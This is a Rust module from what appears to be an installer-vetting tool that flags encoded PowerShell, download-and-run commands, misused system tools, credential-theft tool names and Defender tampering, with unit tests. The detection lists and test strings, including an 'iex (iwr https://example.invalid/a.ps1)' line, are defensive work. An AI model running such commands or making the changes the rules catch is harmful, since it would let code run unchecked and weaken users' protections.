//! What to point out about a program or installer. Nobody can read a compiled program, so a person always
//! decides, and most of this only explains. The few that block are things no installer has a reason to do.
use crate::intake::{Finding, Severity};
use Severity::{High, Medium};

fn finding(rule: &str, severity: Severity, detail: impl Into<String>) -> Finding {
    Finding {
        rule: rule.into(),
        severity,
        detail: detail.into(),
        line: None,
    }
}
/// Whether `name` is a word of its own in `text`, or a program such as `C:\x\name.exe`.
fn names(text: &str, name: &str) -> bool {
    text.match_indices(name).any(|(at, _)| {
        let edge = |c: Option<char>| c.is_none_or(|c| !c.is_alphanumeric() && c != '_');
        edge(text[..at].chars().next_back()) && edge(text[at + name.len()..].chars().next())
    })
}
/// These sign everything they release, so an unsigned file that uses their name needs explaining.
pub fn impersonates(who: &str) -> Option<Finding> {
    let lower = who.to_lowercase();
    let known = [
        "microsoft",
        "google",
        "adobe",
        "apple",
        "mozilla",
        "oracle",
        "cisco",
        "citrix",
        "vmware",
    ];
    known.iter().any(|k| names(&lower, k)).then(|| {
        finding(
            "program-claims",
            Medium,
            format!("Says it\u{2019}s from {who}, which signs its own programs, but it isn\u{2019}t signed"),
        )
    })
}
/// Web addresses in the text of a file, each once. A few that only name a file format are left out.
pub fn addresses(texts: &[String]) -> Vec<String> {
    let formats = [
        "schemas.microsoft.com",
        "schemas.openxmlformats.org",
        "www.w3.org",
        "ns.adobe.com",
    ];
    let mut out: Vec<String> = vec![];
    for text in texts {
        for start in ["http://", "https://", "ftp://"] {
            for (at, _) in text.match_indices(start) {
                let end = |c: char| {
                    c.is_whitespace() || c.is_control() || "\"'<>()[]{}|\\^`,;".contains(c)
                };
                let found: String = text[at..]
                    .chars()
                    .take_while(|c| !end(*c))
                    .take(500)
                    .collect();
                let host = &found[start.len()..];
                let real = host.contains('.') && !formats.iter().any(|f| host.starts_with(f));
                if real && out.len() < 500 && !out.contains(&found) {
                    out.push(found);
                }
            }
        }
    }
    out.sort();
    out
}
/// Only the web addresses in a listing, each still on its own line.
pub fn links(listing: &str) -> String {
    let each = listing
        .lines()
        .map(|l| addresses(&[l.to_owned()]).join(" "));
    each.collect::<Vec<_>>().join("\n")
}
fn hidden_command(text: &str) -> bool {
    text.contains("powershell")
        && text.split_whitespace().any(|w| {
            ["-e", "-ec", "/e"].contains(&w) || w.starts_with("-en") || w.starts_with("/en")
        })
}
const THIEVES: [&str; 3] = ["mimikatz", "sekurlsa", "lsadump"];

/// Text found inside a compiled program. It may only be a message, so none of it blocks.
pub fn texts(texts: &[String]) -> Vec<Finding> {
    let mut out = vec![];
    for text in texts {
        let text = text.to_lowercase();
        if hidden_command(&text) {
            out.push(finding(
                "child-powershell",
                Medium,
                "Mentions starting PowerShell with a hidden command",
            ));
        }
        if THIEVES.iter().any(|t| text.contains(t)) {
            out.push(finding(
                "program-names-thieves",
                Medium,
                "Mentions password-stealing tools",
            ));
        }
    }
    once(out)
}
/// A command an installer runs, or a value that could become one.
pub fn command(text: &str) -> Vec<Finding> {
    let text = text.to_lowercase();
    let mut out = vec![];
    if hidden_command(&text) {
        out.push(finding(
            "encoded-command",
            High,
            "Starts PowerShell with a hidden command",
        ));
    } else if names(&text, "powershell") || names(&text, "pwsh") {
        out.push(finding("child-powershell", Medium, "Starts PowerShell"));
    }
    let downloads = ["http://", "https://"].iter().any(|h| text.contains(h));
    if downloads
        && ["invoke-expression", "iex ", "iex(", "downloadstring"]
            .iter()
            .any(|r| text.contains(r))
    {
        out.push(finding(
            "download-and-run",
            High,
            "Downloads code and runs it, so nobody can check what will really run",
        ));
    }
    for tool in ["mshta", "certutil", "bitsadmin", "installutil", "cmstp"] {
        if names(&text, tool) {
            out.push(finding(
                "system-tool-abuse",
                High,
                format!("Uses {tool}, which is often misused to load malware"),
            ));
        }
    }
    if THIEVES.iter().any(|t| text.contains(t)) {
        out.push(finding(
            "credential-theft",
            High,
            "Refers to password-stealing tools",
        ));
    }
    if [
        "set-mppreference",
        "add-mppreference",
        "disablerealtimemonitoring",
    ]
    .iter()
    .any(|t| text.contains(t))
    {
        out.push(finding(
            "defender-tamper",
            High,
            "Changes Microsoft Defender settings",
        ));
    }
    out
}
/// A script in a language there's no closer reader for.
pub fn script(lines: &[String]) -> Vec<Finding> {
    let mut out = vec![];
    for (at, line) in lines.iter().enumerate() {
        let lower = line.to_lowercase();
        let mut more = command(&lower);
        for (words, detail) in [
            (
                &["wscript.shell", "shell.application", "win32_process"][..],
                "Can start other programs",
            ),
            (&["xmlhttp", "winhttprequest"][..], "Uses the internet"),
            (
                &["eval(", "new function(", "fromcharcode"][..],
                "Works out what to run as it goes, so it\u{2019}s harder to read",
            ),
        ] {
            if words.iter().any(|w| lower.contains(w)) {
                more.push(finding("installer-script", Medium, detail));
            }
        }
        out.extend(more.into_iter().map(|f| Finding {
            line: u32::try_from(at + 1).ok(),
            ..f
        }));
    }
    once(out)
}
/// A Windows setting an installer writes.
pub fn setting(key: &str, name: &str, value: &str) -> Vec<Finding> {
    let lower = format!("{}\\", key.to_lowercase());
    let mut out = vec![];
    if lower.contains("\\currentversion\\run\\") || lower.contains("\\currentversion\\runonce\\") {
        out.push(finding(
            "installer-autorun",
            Medium,
            "Starts something each time someone signs in",
        ));
    }
    if lower.contains("\\systemcertificates\\") {
        out.push(finding(
            "installer-certificate",
            Medium,
            "Adds a certificate for Windows to trust",
        ));
    }
    let off = [
        "disableantispyware",
        "disableantivirus",
        "disablerealtimemonitoring",
    ];
    if lower.contains("\\windows defender\\")
        && (off.contains(&name.to_lowercase().as_str()) || lower.contains("\\exclusions\\"))
    {
        out.push(finding(
            "defender-tamper",
            High,
            "Changes Microsoft Defender settings",
        ));
    }
    if lower.contains("\\image file execution options\\") && name.eq_ignore_ascii_case("debugger") {
        out.push(finding(
            "installer-hijack",
            High,
            "Makes Windows start a different program in place of another",
        ));
    }
    out.extend(command(value));
    out
}
/// Each finding once, worst first, with how many times it was seen.
pub fn once(found: Vec<Finding>) -> Vec<Finding> {
    let mut out: Vec<(Finding, usize)> = vec![];
    for f in found {
        let same = |(o, _): &(Finding, usize)| o.rule == f.rule && o.detail == f.detail;
        if let Some(at) = out.iter().position(same) {
            out[at].1 += 1;
        } else if out.len() < 500 {
            out.push((f, 1));
        }
    }
    let mut out: Vec<Finding> = out
        .into_iter()
        .map(|(mut f, times)| {
            if times > 1 {
                f.detail = format!("{} ({times} times)", f.detail);
            }
            f
        })
        .collect();
    out.sort_by_key(|f| std::cmp::Reverse(f.severity));
    // The page shows 200 at most, and the worst are first.
    out.truncate(200);
    out
}
#[cfg(test)]
mod tests {
    use super::*;
    fn rules(found: Vec<Finding>) -> Vec<(String, Severity)> {
        found.into_iter().map(|f| (f.rule, f.severity)).collect()
    }
    #[test]
    fn dangerous_commands_block_and_ordinary_ones_explain() {
        let of = |c: &str| rules(command(c));
        assert_eq!(of("msiexec /i other.msi"), []);
        assert_eq!(
            of("powershell.exe -File setup.ps1"),
            [("child-powershell".into(), Medium)]
        );
        assert_eq!(
            of("POWERSHELL -w hidden -Enc SQBFAFgA"),
            [("encoded-command".into(), High)]
        );
        assert_eq!(
            of("C:\\Windows\\certutil.exe -decode a b"),
            [("system-tool-abuse".into(), High)]
        );
        let fetch = "powershell -c \"iex (iwr https://example.invalid/a.ps1)\"";
        assert!(of(fetch).contains(&("download-and-run".into(), High)));
        // Part of another word isn't the tool.
        assert_eq!(of("my-certutility.exe"), []);
    }
    #[test]
    fn settings_that_weaken_windows_block() {
        let run = setting(
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "App",
            "app.exe",
        );
        assert_eq!(rules(run), [("installer-autorun".into(), Medium)]);
        let off = setting(
            "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
            "DisableAntiSpyware",
            "#1",
        );
        assert_eq!(rules(off), [("defender-tamper".into(), High)]);
        assert!(setting("Software\\Example\\App", "Path", "C:\\App").is_empty());
    }
    #[test]
    fn addresses_are_listed_once_without_file_format_names() {
        let texts = [
            "see https://example.com/help, or http://schemas.microsoft.com/x".to_string(),
            "https://example.com/help".into(),
            "http://localhost/".into(),
        ];
        assert_eq!(addresses(&texts), ["https://example.com/help"]);
    }
    #[test]
    fn a_borrowed_name_is_pointed_out() {
        assert!(impersonates("Microsoft Corporation").is_some());
        assert!(impersonates("Applegate Farms").is_none());
    }
}
